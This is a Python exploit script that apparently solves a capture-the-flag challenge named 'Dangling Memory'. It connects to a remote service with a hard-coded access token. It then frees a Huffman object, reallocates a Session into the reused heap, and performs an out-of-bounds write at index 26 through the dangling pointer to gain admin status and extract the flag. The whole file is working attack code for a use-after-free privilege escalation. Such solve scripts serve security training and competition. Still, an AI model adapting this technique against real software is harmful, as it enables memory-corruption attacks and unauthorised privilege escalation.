import argparse
import re
import socket
import time


DEFAULT_HOST = "gateway.sanchoi.iahn.hanoi.vn"
DEFAULT_PORT = 30037
DEFAULT_TOKEN = (
    "eyJleHAiOjE3NzU4ODc2MTMsInJvdXRlIjoidGVhbS0xMC0xMi1kYW5nbGluZy1tZW1vcnkt"
    "MTc3NTg4NTgwMyJ9.oVdkRszXO8BLR8wTsUQ18etXXqIUeno_tskxy6O9Mzo"
)


def recv_all(sock, delay=0.12):
    time.sleep(delay)
    chunks = []
    while True:
        try:
            data = sock.recv(4096)
            if not data:
                break
            chunks.append(data)
        except TimeoutError:
            break
        except OSError:
            break
    return b"".join(chunks).decode("utf-8", "ignore")


def send_and_recv(sock, data, label=None):
    if label:
        print(label)
    sock.sendall(data)
    out = recv_all(sock)
    if out:
        print(out, end="" if out.endswith("\n") else "\n")
    return out


def extract_addr(text, kind):
    pattern = rf"{kind} .* at: (0x[0-9a-fA-F]+)"
    match = re.search(pattern, text)
    return int(match.group(1), 16) if match else None


def main():
    parser = argparse.ArgumentParser(description="Solve Dangling Memory")
    parser.add_argument("--host", default=DEFAULT_HOST)
    parser.add_argument("--port", type=int, default=DEFAULT_PORT)
    parser.add_argument("--token", default=DEFAULT_TOKEN)
    args = parser.parse_args()

    print("[STEP 1] Connect to the gateway-backed challenge service")
    sock = socket.create_connection((args.host, args.port), timeout=5)
    sock.settimeout(0.25)
    banner = recv_all(sock)
    print(banner, end="" if banner.endswith("\n") else "\n")

    print("[STEP 2] Send the gateway token to enter the challenge")
    menu = send_and_recv(sock, (args.token + "\n").encode())

    print("[STEP 3] Create a Huffman object and record its heap address")
    out = send_and_recv(sock, b"2\n")
    huffman_addr = extract_addr(out, "Huffman Object")
    if huffman_addr is not None:
        print(f"  - Huffman object @ {hex(huffman_addr)}")

    print("[STEP 4] Free the Huffman object but keep the dangling edit primitive")
    send_and_recv(sock, b"3\n")

    print("[STEP 5] Allocate a Session so it reuses nearby heap space")
    out = send_and_recv(sock, b"1\n")
    session_addr = extract_addr(out, "Session")
    if session_addr is not None:
        print(f"  - Session object @ {hex(session_addr)}")
    if huffman_addr is not None and session_addr is not None:
        print(f"  - Session - Huffman delta = {hex(session_addr - huffman_addr)}")

    print("[STEP 6] Use Edit Huffman after free with out-of-bounds index 26")
    send_and_recv(sock, b"4\n")
    send_and_recv(sock, b"26 1\n", label="  - Writing value 1 to dangling Huffman index 26")

    print("[STEP 7] Check admin status and extract the flag")
    result = send_and_recv(sock, b"5\n")
    match = re.search(r"[A-Za-z0-9_]+\{[^}]+\}", result)
    if not match:
        raise SystemExit("Could not find a flag in the admin output.")

    print()
    print("[FLAG]")
    print(match.group(0))
    sock.close()


if __name__ == "__main__":
    main()
